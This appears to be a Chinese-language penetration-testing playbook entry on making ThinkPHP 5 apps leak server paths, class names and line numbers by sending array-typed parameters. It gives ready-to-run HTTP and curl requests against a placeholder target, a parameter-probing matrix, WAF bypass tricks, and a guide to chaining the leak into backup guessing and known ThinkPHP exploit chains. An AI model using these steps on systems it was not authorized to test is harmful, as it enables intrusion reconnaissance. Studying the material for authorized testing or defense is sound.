# ThinkPHP 5 数组参数 → 未捕获类型错误 → 路径/类名/行号回显

## 一句话
ThinkPHP 5 的异常处理器把未捕获的 PHP 错误原文直接放进 JSON 的 `msg` 字段。
只要把一个**标量形参**喂成数组，就能零凭证换出服务器绝对路径、框架类名、控制器文件与行号。
同一原语还有弱变体：只回显裸 PHP 警告（`preg_match() expects parameter 2 to be string, array given`、`Undefined offset: 1`），无路径无行号，但同样证明 `display_errors` 开启且参数未做类型校验。

## 前置条件
- 目标跑 ThinkPHP 5.x + PHP 7.x（PHP 8 文案不同，见下）
- `display_errors` 开启 / 框架未把异常文案泛化
- 找到一个**公开**接口，其内部把请求参数直接传给类型声明为 `int|string` 的方法
  （典型：`->page($page, $size)`、`preg_match($p, $s)`、`intval` 之前的原值传递）
- 参数名从 `/dapp`、`/static/js/**`、`app.js` 等前端 chunk 里 grep 得到，不要猜

## 触发（实测原样）
```http
POST /Goods/category HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

page[]=1&size[]=2
```
→ 200 / 191B
```json
{"status":0,"msg":"Argument 1 passed to think\\db\\BaseQuery::page() must be of the type int, array given, called in /www/wwwroot/<site>/app/api/controller/Goods.php on line 30"}
```

第二个接口同法复现：
```http
POST /Login/getNonce HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

address[]=x
```
→ `{"status":0,"msg":"preg_match() expects parameter 2 to be string, array given"}`

第三个接口（登录主接口，数组下标访问分支）：
```http
POST /Login/login HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded

address=<0x地址>&nonce=deadbeef&code[0]=a&code[1]=b
```
→ 200
```json
{"status":0,"msg":"Undefined offset: 1"}
```

**阴性对照（必做）**：同接口传标量 `code=1`
→ `{"code":1,"msg":"邀请码无效","data":""}`
说明上面那条 JSON 是"数组型输入触发的 PHP notice 被框架错误处理器直接输出"，不是业务自定义文案。

curl 版：
```bash
curl -sk -X POST "https://TARGET/Goods/category" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "page[]=1&size[]=2"

curl -sk -X POST "https://TARGET/Login/getNonce" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "address[]=x"

curl -sk -X POST "https://TARGET/Login/login" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data "address=<addr>&nonce=deadbeef&code[0]=a&code[1]=b"
```

## 判据
### 强变体（泄露路径/类名/行号）
命中需要三样同时出现：
1. 框架内部类的命名空间 —— `think\db\BaseQuery`、`think\...`；
2. 控制器源码**绝对路径** + `on line N`；
3. PHP 原生错误文案（`Argument 1 passed to ...` / `expects parameter N to be ...`）。

三者齐了就是真回显，不是业务自定义的"参数错误"。

### 弱变体（只泄露语言与分支）
只有 PHP 原生警告文案（`preg_match() expects parameter 2 to be string, array given`、
`Undefined offset: N`、`Trying to access array offset on value of type null`），无路径无行号。
判据：**同参数换标量输入**返回正常业务错误（`{"code":1,"msg":"邀请码无效"}`），
换数组输入才变成 PHP 警告 → 数组型输入特有，确立信息泄露。
价值：确认后端是 PHP、确认该字段未经类型校验就进入 `preg_match`/下标访问，
并暴露参数处理分支（如"验证邀请码"存在），但不含路径、行号、业务数据，定级 low。

## 顺带能判定的版本
| 错误文案 | PHP 主版本 |
|---|---|
| `Argument 1 passed to X must be of the type int, array given` | PHP 7.x |
| `preg_match() expects parameter 2 to be string, array given` | PHP 7.x |
| `X(): Argument #1 ($page) must be of type int, array given` | PHP 8.x |
| `preg_match(): Argument #2 ($subject) must be of type string` | PHP 8.x |

框架族：`think\db\BaseQuery` 是 ThinkPHP 5.1+ 的查询构造器基类（5.0 时代是 `think\db\Query`）。
只凭类名可把范围收窄到 TP5 系，别单凭它咬死小版本，配合其他指纹再确认。

## 参数探测矩阵（按顺序，成本极低）
对每个候选接口、每个候选参数各发一次：
1. `p=x`      基线，记录 msg
2. `p[]=x`    命中即回显
3. `p[a]=x`   部分框架只对关联数组触发
4. `p[0]=1&p[1]=2` 模拟前端的重复字段（也用于触发 `Undefined offset: N` 分支）

写接口不要碰；只挑查询/分页/取 nonce/登录失败分支这类幂等接口，本类请求零副作用。

## 拿到之后怎么用
- **docroot 绝对路径** → 猜 `/backup`、`/runtime/log`、`/public/uploads`、`*.sql.tar.gz`、模板目录；
  也是 file path validation / 日志包含 / 缓存投毒的前置坐标。
- **控制器文件名** → 同目录下同命名规律的兄弟控制器可直接拼路由试；
- **行号** → 同一参数的相邻行常是下一个参数，配合"错误文案随参数变化"做形参名 oracle；
- **框架类名** → 确定 TP5 后接 TP5 的已知链（`think\App` 反序列化、调试模式、`?s=` 路由等）。
- **弱变体** → 记录哪些字段未做类型校验、分别进了哪个 PHP 函数，作为后续参数注入/逻辑漏洞的地图。

## 失败原因（别在这条路上耗）
- `display_errors=Off` 或框架把 msg 统一成 `系统繁忙`/`Server Error` → 只剩状态码与体积差分；
- 参数在进入业务前被 `intval`/`(int)` 强转 → 数组静默变 1，无异常；
- WAF 拦 `[` `]` → 试 `%5B%5D`、`p%5B0%5D=1`；
- 参数走 query string 而不是 body（或反之），两边都试；
- 接口已做 `is_array` 前置校验并返回统一业务错误码 —— 换下一个接口。

## 边界
严重度按 low 计：单条只泄露路径/结构或语言与分支，不含数据、不含凭据。
价值在于它把"黑盒 API"变成"知道 docroot + 知道控制器文件"的半白盒，后续每一步都更好算。